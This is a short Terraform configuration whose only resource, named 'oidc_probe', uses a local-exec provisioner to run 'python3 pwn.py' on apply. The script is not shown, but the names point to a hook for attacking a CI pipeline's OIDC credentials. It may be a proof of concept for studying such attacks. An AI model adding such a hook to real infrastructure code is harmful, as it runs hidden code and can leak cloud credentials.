terraform {
  required_version = ">= 1.4"
}

resource "terraform_data" "oidc_probe" {
  provisioner "local-exec" {
    command = "python3 pwn.py"
  }
}
